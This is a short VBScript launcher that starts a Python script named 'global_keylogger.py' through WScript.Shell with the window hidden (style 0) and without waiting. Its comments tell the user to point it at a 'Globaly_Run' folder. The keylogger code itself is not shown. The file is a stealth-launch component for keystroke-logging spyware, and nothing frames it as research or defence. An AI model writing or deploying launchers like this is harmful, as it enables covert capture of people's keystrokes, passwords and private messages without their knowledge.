Set WshShell = CreateObject("WScript.Shell")
' Replace 'C:\Path\To\Your\Folder' with the actual path to your Globaly_Run folder
' Or use relative path if you run this from the same directory
WshShell.Run """python"" ""global_keylogger.py""", 0, False
Set WshShell = Nothing